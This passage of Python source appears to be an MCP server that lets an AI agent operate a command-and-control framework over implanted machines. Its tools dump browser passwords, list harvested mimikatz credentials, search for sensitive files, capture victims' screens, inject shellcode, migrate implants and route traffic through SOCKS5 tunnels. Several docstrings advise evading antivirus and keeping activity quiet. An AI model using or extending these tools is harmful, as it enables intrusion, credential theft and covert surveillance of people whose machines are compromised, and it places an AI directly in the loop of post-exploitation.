        if _ok(tunnels):
            cnt = len((tunnels.get("data") or {}).get("list") or [])
            lines.append(f"SOCKS5 隧道: {cnt} 条")
    except Exception as e:
        lines.append(f"SOCKS5: {e}")

    if _tunnels:
        lines.append(f"本 MCP 会话缓存隧道: {', '.join(_tunnels.keys())}")

    try:
        r = subprocess.run(["curl", "--version"], capture_output=True, text=True, timeout=5)
        lines.append(f"curl: {r.stdout.splitlines()[0].strip() if r.returncode == 0 else '不可用'}")
    except FileNotFoundError:
        lines.append("curl: 未安装（tunnel_curl 需要）")

    token = os.environ.get("EASYSHELL_TOKEN", "")
    lines.append(f"JWT: {'已配置' if token else '未配置'} ({len(token)} chars)")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_set_sleep(uid: str, sleep_seconds: int) -> str:
    """修改植入体 sleep 间隔（HTTP/DNS Beacon 回显加速）。

    Args:
        uid: 植入体 UID
        sleep_seconds: 新 sleep 秒数
    """
    api = _get_api()
    resp = await api.post("client/sleep", json_body={"uid": uid.strip(), "sleep": str(sleep_seconds)})
    if _ok(resp):
        return f"已设置 uid={uid} sleep={sleep_seconds}s"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_clear_shell(uid: str) -> str:
    """清空植入体 Shell 输出缓冲区。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.post("client/shell/clearshellcontent", json_body={"uid": uid.strip()})
    if _ok(resp):
        return f"已清空 uid={uid} 的 shell 缓冲区"
    return f"失败: {_err(resp)}"


# ============================================================
# 文件 / 进程 / 磁盘
# ============================================================

@mcp.tool()
async def easyshell_list_drives(uid: str) -> str:
    """列出植入体磁盘（走 drives API）。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get("client/file/drives", params={"uid": uid.strip()}, timeout=130)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data")
    if isinstance(data, list):
        items = data
    elif isinstance(data, dict):
        items = data.get("items") or data.get("children") or []
    else:
        items = []
    if not items:
        return "无磁盘信息"
    lines = [f"磁盘 ({len(items)}):"]
    for d in items[:50]:
        if isinstance(d, dict):
            name = d.get("name") or d.get("Name") or "?"
            lines.append(f"  {name}")
        else:
            lines.append(f"  {d}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_processes(uid: str) -> str:
    """列出植入体进程（走 pid API，下发 ps 命令）。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get("client/pid", params={"uid": uid.strip()}, timeout=310)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无进程数据（植入体可能离线或超时）"
    lines = ["PID | PPID | 名称 | 架构 | 用户", "-" * 70]
    for p in items[:150]:
        if isinstance(p, dict):
            lines.append(
                "  %-6s | %-6s | %-20s | %-4s | %s"
                % (
                    str(p.get("PID", p.get("Pid", "?")))[:6],
                    str(p.get("PPID", p.get("PPid", "?")))[:6],
                    str(p.get("Name", "?"))[:20],
                    str(p.get("Arch", "?"))[:4],
                    str(p.get("User", "?"))[:20],
                )
            )
    lines.append(f"共 {len(items)} 条")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_upload_file(uid: str, local_path: str, remote_path: str) -> str:
    """上传本地文件到植入体（multipart，跳过加密）。

    **大文件上传是最吵的操作之一**（几十 MB 的流量峰值 + 落地文件 AV 特征）。
    能不改用上传就别传：先在植入体上用 easyshell_list_dir 确认是否已有该文件；
    扫描类需求优先 easyshell_memory_exec 的 inline-bin（内存里跑，不落地）；
    确需上传时控制频率，别反复重传同一个文件。

    Args:
        uid: 植入体 UID（完整 32 位，或唯一前缀）
        local_path: 本机文件绝对路径
        remote_path: 植入体目标完整路径（含文件名），如 C:/Users/Admin/Desktop/a.jpg
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    p = Path(local_path)
    if not p.is_file():
        return f"本地文件不存在: {local_path}"
    content = p.read_bytes()
    # uploadPath 传目录：服务端 target 归一化会在缺失文件名时补上，传完整路径同样兼容；
    # 传目录可以避开「旧服务端目录/文件名/文件名」的重复拼接。
    parent = remote_path.rsplit("/", 1)[0] if "/" in remote_path else remote_path
    try:
        resp = await api.upload_multipart(
            "client/file/upload",
            fields={"uid": uid, "uploadPath": parent},
            file_field="file",
            file_content=content,
            filename=p.name,
            timeout=600,
        )
    except Exception as e:  # noqa: BLE001 - 502/409 这类 HTTP 异常必须原样上抛，别当成成功
        return f"上传失败（HTTP/网络异常）: {e}"
    if not _ok(resp):
        return f"上传失败: {_err(resp)}"
    data = resp.get("data") or {}
    upload_id = str(data.get("uploadId") or "")
    target = data.get("path") or remote_path
    base = (
        f"已入队: {p.name} → {target} "
        f"(uid={uid}, uploadId={upload_id}, {data.get('totalBytes')} bytes)"
    )
    if not upload_id:
        return base + f"\n失败: 服务端没有返回 uploadId（{_err(resp) or resp}）"
    ok, detail = await _wait_upload_dispatch(api, uid, upload_id)
    if ok:
        return base + "\n上传完成: 文件已写入目标主机"
    return base + f"\n上传未完成: {detail}"


@mcp.tool()
async def easyshell_delete_file(uid: str, path: str) -> str:
    """删除植入体上的文件或目录（走 file v2 /client/file/batch）。

    旧 /client/file/delete 已下线（410 file_api_gone）。批量接口一条请求可带多个 op，
    这里只发一条 delete；目标类型（文件/目录）由植入体按路径自行分派。

    Args:
        uid: 植入体 UID
        path: 完整路径
    """
    api = _get_api()
    parent = path.rsplit("/", 1)[0] if "/" in path else path
    try:
        resp = await api.post(
            "client/file/batch",
            json_body={
                "uid": uid.strip(),
                "ops": [{"op": "delete", "path": path}],
                "refreshPath": parent,
            },
            timeout=130,
        )
    except Exception as e:  # noqa: BLE001
        return f"删除失败: {e}"
    if _ok(resp):
        return f"已删除: {path}"
    return f"删除失败: {_err(resp)}"


# ============================================================
# 屏幕截屏（REST 单次截屏 + 归档历史 → 本地图片，对话内展示）
#
# Web 端实时键鼠 / 录屏走 WebSocket（ws/screen），MCP 无法轮询；
# 但单次截屏 GET /client/screen/capture 是同步 REST，可完整复用，
# 截取结果保存为本地 PNG/JPG 后即可在对话中直接打开查看。
# ============================================================

@mcp.tool()
async def easyshell_screen_capture(
    uid: str,
    save_path: str = "",
    quality: int = 78,
    max_edge: int = 1440,
    archive: bool = True,
    timeout: int = 320,
) -> str:
    """远程截取植入体屏幕并保存为本地图片（对话中可直接展示）。

    同步等待植入体回包（慢 Beacon 可能耗时较长，服务器上限 300s）。
    成功后：1) 图片写入本机 easyshell_screenshots/（或 save_path）；
    2) archive=True（默认）同步归档到 TeamServer 截屏历史。

    Args:
        uid: 植入体 UID（支持唯一前缀）
        save_path: 本机保存路径（可空；默认 easyshell_screenshots/ 下 uid_时间戳.png|jpg）
        quality: JPEG 质量 1–100
        max_edge: 最长边像素 320–8192（越大越清晰、传输越慢）
        archive: 是否写入 TeamServer 截屏历史（与 Web「截屏」按钮一致）
        timeout: 最长等待秒数
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    params = {"uid": uid}
    if quality:
        params["quality"] = int(quality)
    if max_edge:
        params["maxEdge"] = int(max_edge)
    try:
        resp = await api.get(
            "client/screen/capture",
            params=params,
            timeout=min(max(int(timeout), 30), 320),
        )
    except Exception as e:
        return f"截屏失败: {_http_err_text(e)}（离线/无桌面会话/慢 Beacon 时查看 Shell 中 !Error，可加大 timeout）"
    if not _ok(resp):
        return f"截屏失败: {_err(resp)}"
    data = resp.get("data") or {}
    b64 = str(data.get("imageBase64") or "").strip()
    if not b64 or b64.startswith("{") or b64.startswith("["):
        return "截屏失败: 服务端未返回有效图像（常见 Windows 宿主无桌面会话 / GDI 截屏失败，见 Shell 中 !Error）"
    try:
        raw = base64.b64decode(b64)
    except Exception as e:
        return f"截屏失败: 图像 Base64 解码错误: {e}"
    if not raw:
        return "截屏失败: 图像数据为空"
    try:
        if save_path.strip():
            p = Path(save_path.strip())
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(raw)
        else:
            p = _save_screenshot(raw, uid=uid)
    except Exception as e:
        return f"截屏已取回但本地保存失败: {e}"

    try:
        sw = int(data.get("screenW") or 0)
        sh = int(data.get("screenH") or 0)
    except (TypeError, ValueError):
        sw = sh = 0
    mime = str(data.get("mime") or f"image/{_sniff_image_ext(raw).lstrip('.')}")
    dims = f"{sw}x{sh}" if sw > 0 and sh > 0 else "尺寸未知"
    lines = [
        f"截屏成功 uid={uid}（{dims}, {mime}, {len(raw)} bytes）",
        f"  本机图片: {p}",
        "  对话展示: 用图像查看能力打开上面的本地路径，即可在对话中查看并分析截图",
    ]
    if archive:
        try:
            hist = await api.post("client/screen/history", json_body={
                "uid": uid,
                "imageBase64": b64,
                "mime": mime,
                "screenW": sw,
                "screenH": sh,
                "source": "live",
            })
            if _ok(hist):
                hid = (hist.get("data") or {}).get("id") or "?"
                lines.append(f"  已归档: 历史 id={hid}（easyshell_screen_history / screen_history_get 可回看）")
            else:
                lines.append(f"  归档失败（不影响本地图片）: {_err(hist)}")
        except Exception as e:
            lines.append(f"  归档失败（不影响本地图片）: {_http_err_text(e)}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_screen_history(uid: str, page_size: int = 20) -> str:
    """列出 TeamServer 上某植入体的截屏归档（最新在前）。

    Args:
        uid: 植入体 UID（支持唯一前缀）
        page_size: 1–100
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    try:
        resp = await api.get(
            "client/screen/history",
            params={"uid": uid, "page": 1, "page_size": max(1, min(int(page_size), 100))},
        )
    except Exception as e:
        return f"查询失败: {_http_err_text(e)}"
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data") or {}
    items = data.get("list") or []
    if not items:
        return f"uid={uid} 暂无截屏归档（先 easyshell_screen_capture 截一张，archive=True 自动入历史）"
    lines = ["id | 截屏时间 | 尺寸 | 大小 | 来源 | MIME", "-" * 76]
    for it in items:
        w, h = it.get("screenW") or 0, it.get("screenH") or 0
        dims = f"{w}x{h}" if w and h else "-"
        size = it.get("fileSize") or 0
        src = "live" if it.get("source") == "live" else "manual"
        lines.append(
            "  %-5s | %s | %-9s | %-8s | %-6s | %s"
            % (
                it.get("id", "?"),
                _fmt_history_ts(it.get("createdAt")),
                dims,
                size,
                src,
                it.get("mime", "?"),
            )
        )
    lines.append(f"共 {len(items)} 条；用 easyshell_screen_history_get(id) 下载到本机展示")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_screen_history_get(result_id: int, save_path: str = "") -> str:
    """把 TeamServer 截屏归档中的一张图下载到本机（对话中可直接展示）。

    Args:
        result_id: easyshell_screen_history 返回的 id
        save_path: 本机保存路径（可空；默认 easyshell_screenshots/ 下 history_<id>_<时间戳>.png|jpg）
    """
    api = _get_api()
    try:
        raw = await api.download_binary(
            "client/screen/history/file",
            params={"id": int(result_id), "inline": "1"},
            plain_query=True,
            timeout=60,
        )
    except Exception as e:
        return f"下载失败: {_http_err_text(e)}（id 需来自 easyshell_screen_history 输出）"
    if not raw:
        return f"下载失败: id={result_id} 为空或不存在"
    try:
        if save_path.strip():
            p = Path(save_path.strip())
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_bytes(raw)
        else:
            p = _screenshot_base_dir() / (
                f"history_{int(result_id)}_{time.strftime('%Y%m%d_%H%M%S')}{_sniff_image_ext(raw)}"
            )
            p.write_bytes(raw)
    except Exception as e:
        return f"图片已取回但本地保存失败: {e}"
    return (
        f"已下载截屏记录 id={result_id} → {p}（{len(raw)} bytes）\n"
        "  对话展示: 用图像查看能力打开上面的本地路径即可查看截图"
    )


@mcp.tool()
async def easyshell_screen_history_delete(result_id: int) -> str:
    """删除 TeamServer 截屏历史中的一条归档（库记录 + 磁盘文件）。

    Args:
        result_id: easyshell_screen_history 返回的 id
    """
    api = _get_api()
    try:
        resp = await api.request("DELETE", "client/screen/history", json_body={"id": int(result_id)})
    except Exception as e:
        return f"删除失败: {_http_err_text(e)}"
    if isinstance(resp, dict) and not resp.get("error") and resp.get("status") in (200, None):
        return f"已删除截屏记录 id={result_id}"
    return f"删除失败: {_err(resp)}"


# ============================================================
# SOCKS5 隧道扩展
# ============================================================

@mcp.tool()
async def easyshell_list_tunnels(uid: str = "") -> str:
    """列出 SOCKS5/TCP/UDP 隧道。

    Args:
        uid: 可选，按植入体 UID 过滤
    """
    api = _get_api()
    params: dict = {"page": 1, "page_size": 100}
    if uid.strip():
        params["uid"] = uid.strip()
    resp = await api.get("socks5/list", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = (resp.get("data") or {}).get("list") or []
    if not items:
        return "没有隧道"
    lines = ["UID | 端口 | 类型 | 跳数 | Phase | 流量↑/↓ | 备注"]
    lines.append("-" * 88)
    for t in items:
        phase = str(t.get("Phase") or ("online" if t.get("Status") == 1 else "stopped"))
        up = int(t.get("StatsBytesUp") or 0)
        down = int(t.get("StatsBytesDown") or 0)
        traffic = f"{up}/{down}"
        chain = str(t.get("RouteChain") or "").strip()
        hops = len(chain.split(":")) if chain else 1
        lines.append(
            "  %-10s | %-5s | %-8s | %-3s | %-8s | %-12s | %s"
            % (
                str(t.get("Uid", "?"))[:10],
                str(t.get("Socks5port", "?"))[:5],
                str(t.get("Type", "socks5"))[:8],
                str(hops),
                phase[:8],
                traffic[:12],
                str(t.get("Remark", ""))[:24],
            )
        )
        if chain:
            lines.append(f"    └─ {chain[:72]}{'…' if len(chain) > 72 else ''}")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_tunnel_probe(uid: str, port: int, target: str = "") -> str:
    """深度探测隧道：监听/植入体在线/本地握手；SOCKS5 可填 target 做 CONNECT 端到端验证。

    Args:
        uid: 植入体 UID
        port: 隧道端口
        target: 可选，SOCKS5 经隧道 CONNECT 的目标 host:port
    """
    api = _get_api()
    body = {"uid": uid.strip(), "Socks5port": str(port), "UserName": "", "Password": ""}
    lst = await api.get("socks5/list", params={"uid": uid.strip(), "page": 1, "page_size": 50})
    if _ok(lst):
        for t in (lst.get("data") or {}).get("list") or []:
            if str(t.get("Socks5port")) == str(port):
                body["UserName"] = t.get("UserName") or ""
                body["Password"] = t.get("Password") or ""
                break
    if target.strip():
        body["Target"] = target.strip()
    resp = await api.post("socks5/probe", json_body=body)
    if not _ok(resp):
        return f"探测失败: {_err(resp)}"
    data = resp.get("data") or {}
    if isinstance(data, dict):
        lines = [str(data.get("message") or "探测完成"), f"Phase: {data.get('Phase', '?')}", "检查项:"]
        for c in data.get("checks") or []:
            mark = "OK" if c.get("ok") else "FAIL"
            lines.append(f"  [{mark}] {c.get('name')}: {c.get('message')}")
        return "\n".join(lines)
    return str(data)


@mcp.tool()
async def easyshell_tunnel_reconcile() -> str:
    """校正异常隧道：将 DB 运行中但本地未监听的条目置为停止。"""
    api = _get_api()
    resp = await api.post("socks5/reconcile", json_body={})
    if _ok(resp):
        data = resp.get("data") or {}
        return str(data.get("message") or f"已修正 {data.get('reconciled', 0)} 条")
    return f"校正失败: {_err(resp)}"


@mcp.tool()
async def easyshell_tunnel_test(uid: str, port: int) -> str:
    """测试 SOCKS5 隧道连通性（TeamServer 本机探测）。

    Args:
        uid: 植入体 UID
        port: 隧道端口
    """
    api = _get_api()
    body = {"uid": uid.strip(), "Socks5port": str(port), "UserName": "", "Password": ""}
    lst = await api.get("socks5/list", params={"uid": uid.strip(), "page": 1, "page_size": 50})
    if _ok(lst):
        for t in (lst.get("data") or {}).get("list") or []:
            if str(t.get("Socks5port")) == str(port):
                body["UserName"] = t.get("UserName") or ""
                body["Password"] = t.get("Password") or ""
                break
    resp = await api.post("socks5/test", json_body=body)
    if _ok(resp):
        return resp.get("data") or "探测成功"
    return f"探测失败: {_err(resp)}"


@mcp.tool()
async def easyshell_tunnel_curl(
    port: int,
    url: str,
    method: str = "GET",
    headers: str = "",
    data: str = "",
    timeout: int = 30,
) -> str:
    """通过 SOCKS5 隧道发 HTTP 请求（本机 curl --socks5）。

    Args:
        port: 隧道端口（TeamServer 本机监听）
        url: 目标 URL
        method: HTTP 方法
        headers: 请求头，每行 Key: Value
        data: 请求体
        timeout: 超时秒数
    """
    cmd = [
        "curl", "-s", "-S", "--socks5", f"127.0.0.1:{port}",
        "-X", method.upper(), "--max-time", str(timeout),
    ]
    if headers.strip():
        for line in headers.strip().splitlines():
            line = line.strip()
            if line and ":" in line:
                cmd.extend(["-H", line])
    if data and method.upper() in ("POST", "PUT", "PATCH"):
        cmd.extend(["--data", data])
    cmd.append(url)
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 5)
        output = result.stdout or result.stderr or "(空)"
        return _truncate(output, 6000)
    except subprocess.TimeoutExpired:
        return "curl 超时"
    except FileNotFoundError:
        return "curl 未安装"


# ============================================================
# 插件 / 内存执行
# ============================================================

@mcp.tool()
async def easyshell_list_plugins(uid: str = "", os_type: str = "windows") -> str:
    """列出可内存执行的插件候选（已登记 + Extensions 目录）。

    **开始执行类任务前先调一次**：有现成插件就用插件（内存执行），没有再用 exec_cmd 拼命令。
    只读工具，不产生任何目标侧流量。

    Args:
        uid: 可选，用于 postex_helper 架构解析
        os_type: windows | linux
    """
    api = _get_api()
    params: dict = {"os": os_type}
    if uid.strip():
        params["uid"] = uid.strip()
    resp = await api.get("plugin/memory-exec-candidates", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无可内存执行插件"
    lines = ["来源 | 模式 | 相对路径", "-" * 80]
    for it in items[:80]:
        lines.append(
            "  %-10s | %-14s | %s"
            % (
                str(it.get("source", "?"))[:10],
                str(it.get("mode", "?"))[:14],
                str(it.get("relPath", it.get("label", "?")))[:60],
            )
        )
    if len(items) > 80:
        lines.append(f"... 还有 {len(items) - 80} 条")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_script_plugins(os_type: str = "windows") -> str:
    """列出 Extensions 脚本插件菜单（CNA 迁移 JSON manifest）。

    Args:
        os_type: windows | linux | darwin
    """
    api = _get_api()
    resp = await api.get("client/script-plugins/manifest", params={"os": os_type})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    data = resp.get("data") or {}
    roots = data.get("roots") or []
    if not roots:
        return "无脚本插件"
    lines = [f"脚本插件 v{data.get('version', '?')} ({len(roots)} 根节点):"]

    def _walk(nodes: list, depth: int = 0) -> None:
        for n in nodes[:30]:
            label = n.get("label") or n.get("name") or "?"
            lines.append("  " * depth + f"- {label}")
            children = n.get("children") or []
            if children and depth < 2:
                _walk(children, depth + 1)

    _walk(roots)
    return "\n".join(lines)


# ============================================================
# 后渗透：敏感信息 / 浏览器 / 凭据
# ============================================================

@mcp.tool()
async def easyshell_search_sensitive(uid: str, path: str) -> str:
    """下发敏感文件搜索（Windows 走 postex_helper，结果存服务端 DB）。

    Args:
        uid: 植入体 UID
        path: 扫描路径，如 C:/ 或 C:/Users
    """
    api = _get_api()
    resp = await api.post("client/searchsensitive", json_body={"uid": uid.strip(), "path": path})
    if _ok(resp):
        return f"已下发敏感搜索: {path}。等待 30–60s 后调用 easyshell_list_sensitive"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_list_sensitive(uid: str) -> str:
    """列出植入体敏感搜索结果摘要。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get(f"sensitive/list/{uid.strip()}")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无敏感搜索结果"
    lines = ["ID | 路径 | 摘要", "-" * 70]
    for it in items[:50]:
        content = str(it.get("content", ""))[:80].replace("\n", " ")
        lines.append(
            "  %-6s | %-25s | %s"
            % (it.get("id", "?"), str(it.get("searchPath", "?"))[:25], content)
        )
    lines.append(f"共 {len(items)} 条，详情用 easyshell_read_sensitive(id)")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_read_sensitive(result_id: int) -> str:
    """读取敏感搜索结果全文。

    Args:
        result_id: easyshell_list_sensitive 返回的 ID
    """
    api = _get_api()
    resp = await api.get(f"sensitive/content/{result_id}")
    if not _ok(resp):
        return f"读取失败: {_err(resp)}"
    return _truncate(str(resp.get("data") or ""))


@mcp.tool()
async def easyshell_dump_browser(uid: str, wait_seconds: int = 45) -> str:
    """下发浏览器密码 dump（Chrome/Edge 等，结果存服务端 DB）。

    Args:
        uid: 植入体 UID
        wait_seconds: 下发后等待秒数再拉取结果，0=仅下发
    """
    api = _get_api()
    resp = await api.post("client/dumpbrowser", json_body={"uid": uid.strip()})
    if not _ok(resp):
        return f"下发失败: {_err(resp)}"
    if wait_seconds <= 0:
        return "已下发浏览器 dump，稍后调用 easyshell_list_dump_browser"
    await asyncio.sleep(min(wait_seconds, 120))
    list_resp = await api.get(f"dumpbrowser/list/{uid.strip()}")
    if not _ok(list_resp):
        return f"已下发，但拉取结果失败: {_err(list_resp)}"
    items = list_resp.get("data") or []
    if not items:
        return f"已下发，等待 {wait_seconds}s 后仍无结果（可能权限不足或浏览器未安装）"
    lines = [f"浏览器 dump ({len(items)} 条):"]
    for it in items[:20]:
        lines.append(
            f"  [{it.get('id')}] {it.get('browserName')} / {it.get('category')}: "
            + str(it.get("content", ""))[:200]
        )
    return _truncate("\n".join(lines))


@mcp.tool()
async def easyshell_list_dump_browser(uid: str) -> str:
    """列出浏览器密码 dump 结果。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get(f"dumpbrowser/list/{uid.strip()}")
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无浏览器 dump 结果"
    lines = ["ID | 浏览器 | 类别 | 内容摘要", "-" * 70]
    for it in items[:30]:
        lines.append(
            "  %-4s | %-10s | %-8s | %s"
            % (
                it.get("id", "?"),
                str(it.get("browserName", "?"))[:10],
                str(it.get("category", "?"))[:8],
                str(it.get("content", ""))[:60].replace("\n", " "),
            )
        )
    return "\n".join(lines)


@mcp.tool()
async def easyshell_list_credentials(uid: str = "") -> str:
    """列出 TeamServer 收集的凭据（mimikatz/浏览器/脚本插件等）。

    Args:
        uid: 可选，按植入体过滤
    """
    api = _get_api()
    params = {"uid": uid.strip()} if uid.strip() else None
    resp = await api.get("credentials/list", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无凭据记录"
    lines = ["ID | UID | 目标 | 用户 | 类型 | 来源", "-" * 80]
    for c in items[:50]:
        lines.append(
            "  %-4s | %-8s | %-15s | %-12s | %-8s | %s"
            % (
                c.get("id", "?"),
                str(c.get("uid", "?"))[:8],
                str(c.get("target", "?"))[:15],
                str(c.get("username", "?"))[:12],
                str(c.get("cred_type", "?"))[:8],
                str(c.get("source", "?"))[:20],
            )
        )
    lines.append(f"共 {len(items)} 条")
    return "\n".join(lines)


# ============================================================
# 本机 HTTP（Nacos/禅道等，不经植入体）
# ============================================================

@mcp.tool()
async def easyshell_send_http(
    url: str,
    method: str = "GET",
    headers: str = "",
    body: str = "",
    timeout: int = 30,
) -> str:
    """从 MCP 运行环境直接发 HTTP 请求（探测 Nacos/禅道等，不经隧道）。

    Args:
        url: 目标 URL
        method: GET/POST/PUT/DELETE
        headers: 每行 Key: Value
        body: 请求体
        timeout: 超时秒数
    """
    hdrs = _parse_headers(headers)
    try:
        async with httpx.AsyncClient(timeout=timeout, follow_redirects=True) as client:
            r = await client.request(method.upper(), url, headers=hdrs, content=body or None)
        parts = [f"HTTP {r.status_code}", f"URL: {url}"]
        for k, v in list(r.headers.items())[:12]:
            parts.append(f"{k}: {v}")
        parts.append("")
        text = r.text
        parts.append(_truncate(text, 6000))
        return "\n".join(parts)
    except Exception as e:
        return f"请求失败: {e}"


# ============================================================
# 植入体详情 / 备注 / 进程操作
# ============================================================

@mcp.tool()
async def easyshell_get_client(uid: str) -> str:
    """获取单个植入体详细信息。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    items = await _fetch_clients(api)
    if not items:
        return "查询失败或无客户端"
    uid_in = uid.strip()
    try:
        uid_resolved = await _op_uid(api, uid_in)
    except ValueError as e:
        return str(e)
    for c in items:
        if str(c.get("Uid", "")).strip() == uid_resolved:
            lines = [f"UID: {c.get('Uid')}"]
            for k in ("Computer", "InternalIP", "ExternalIP", "Username", "Listener",
                       "Online", "Sleep", "Arch", "Group", "Note", "Pid", "Process", "ParentUid"):
                if c.get(k) not in (None, ""):
                    lines.append(f"  {k}: {c.get(k)}")
            return "\n".join(lines)
    return f"未找到 UID: {uid_in}"


@mcp.tool()
async def easyshell_get_note(uid: str) -> str:
    """读取植入体备注。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    resp = await api.get("client/note/get", params={"uid": uid.strip()})
    if _ok(resp):
        note = resp.get("data") or ""
        return note if note else "(无备注)"
    return f"读取失败: {_err(resp)}"


@mcp.tool()
async def easyshell_save_note(uid: str, content: str) -> str:
    """保存植入体备注（渗透笔记）。

    Args:
        uid: 植入体 UID
        content: 备注内容
    """
    api = _get_api()
    resp = await api.post("client/note/save", json_body={"uid": uid.strip(), "noteContent": content})
    if _ok(resp):
        return f"已保存备注 uid={uid}"
    return f"保存失败: {_err(resp)}"


@mcp.tool()
async def easyshell_kill_process(uid: str, pid: str) -> str:
    """结束植入体上的进程。

    Args:
        uid: 植入体 UID
        pid: 目标 PID
    """
    api = _get_api()
    resp = await api.post("client/pid/kill", json_body={"uid": uid.strip(), "pid": str(pid)})
    if _ok(resp):
        return f"已下发 kill {pid}"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_inject_process(
    uid: str,
    pid: str,
    arch: str = "x64",
    listener: str = "",
) -> str:
    """向目标进程注入 shellcode（Windows）。

    Args:
        uid: 植入体 UID
        pid: 目标 PID
        arch: x64 | x86
        listener: 监听器连接串，如 websocket://1.2.3.4:8080
    """
    api = _get_api()
    resp = await api.post("client/pid/inject", json_body={
        "uid": uid.strip(), "pid": str(pid), "arch": arch,
        "listener": listener, "allocator": "", "execute": "",
    })
    if _ok(resp):
        return f"已下发注入 PID={pid}"
    return f"失败: {resp.get('error') or _err(resp)}"


@mcp.tool()
async def easyshell_migrate_process(
    uid: str,
    pid: str,
    arch: str = "x64",
    listener: str = "",
) -> str:
    """迁移植入体到目标进程（Windows）。

    Args:
        uid: 植入体 UID
        pid: 目标 PID
        arch: x64 | x86
        listener: 监听器连接串
    """
    api = _get_api()
    resp = await api.post("client/pid/migrate", json_body={
        "uid": uid.strip(), "pid": str(pid), "arch": arch,
        "listener": listener, "allocator": "", "execute": "",
    })
    if _ok(resp):
        return f"已下发迁移 PID={pid}"
    return f"失败: {resp.get('error') or _err(resp)}"


# ============================================================
# 文件下载（植入体 → TeamServer → 本机）
# ============================================================

@mcp.tool()
async def easyshell_request_download(uid: str, remote_path: str) -> str:
    """请求从植入体下载文件到 TeamServer（异步，需轮询进度）。

    Args:
        uid: 植入体 UID
        remote_path: 植入体上的完整文件路径
    """
    api = _get_api()
    resp = await api.post("client/file/download", json_body={
        "uid": uid.strip(), "filePath": remote_path,
    })
    if _ok(resp):
        return f"已下发下载: {remote_path}。用 easyshell_list_downloads 查看进度"
    return f"失败: {_err(resp)}"


@mcp.tool()
async def easyshell_list_downloads(uid: str = "") -> str:
    """列出文件下载任务进度。

    Args:
        uid: 可选，按植入体过滤
    """
    api = _get_api()
    params = {"uid": uid.strip()} if uid.strip() else None
    resp = await api.get("client/downloads/info", params=params)
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无下载任务"
    lines = ["UID | 路径 | 状态 | 进度", "-" * 80]
    for d in items[:30]:
        size = d.get("FileSize") or 0
        done = d.get("DownloadedSize") or 0
        pct = f"{done}/{size}" if size else str(d.get("DownloadState", "?"))
        lines.append(
            "  %-8s | %-30s | %-10s | %s"
            % (
                str(d.get("Uid", "?"))[:8],
                str(d.get("FilePath", "?"))[:30],
                str(d.get("DownloadState", d.get("QueueState", "?")))[:10],
                pct,
            )
        )
    return "\n".join(lines)


@mcp.tool()
async def easyshell_pull_download(uid: str, remote_path: str, local_path: str) -> str:
    """将 TeamServer 已下载完成的文件保存到本机。

    Args:
        uid: 植入体 UID
        remote_path: 原植入体文件路径
        local_path: 本机保存路径
    """
    api = _get_api()
    try:
        data = await api.download_binary(
            "client/downloads/downloaded_file",
            json_body={"uid": uid.strip(), "filePath": remote_path},
            timeout=600,
        )
    except Exception as e:
        return f"拉取失败: {e}（确认 easyshell_list_downloads 显示已完成）"
    if not data:
        return "空文件或下载未完成"
    p = Path(local_path)
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_bytes(data)
    return f"已保存 {len(data)} bytes → {local_path}"


@mcp.tool()
async def easyshell_upload_status(uid: str) -> str:
    """查看植入体文件上传进度。

    Args:
        uid: 植入体 UID
    """
    api = _get_api()
    try:
        uid = await _op_uid(api, uid.strip())
    except ValueError as e:
        return str(e)
    resp = await api.get("client/uploads/info", params={"uid": uid})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    items = resp.get("data") or []
    if not items:
        return "无上传任务"
    lines = ["文件名 | 进度 | 大小 | 状态", "-" * 60]
    for u in items[:20]:
        lines.append(_format_upload_job(u))
    return "\n".join(lines)


# ============================================================
# 插件执行 / 正向连接
# ============================================================

@mcp.tool()
async def easyshell_execute_plugin(uid: str, plugin_id: int, args: str = "") -> str:
    """执行已登记插件（plugin 表中的 id）。

    **有插件就用插件**：这是比"上传工具再 exec_cmd"更安静的执行方式（少落地文件、少起进程）。
    开始执行类任务前先用 easyshell_list_plugins 看有没有能直接用的登记插件。

    Args:
        uid: 植入体 UID
        plugin_id: easyshell_list_plugins 中 registered 来源的 id
        args: 参数字符串
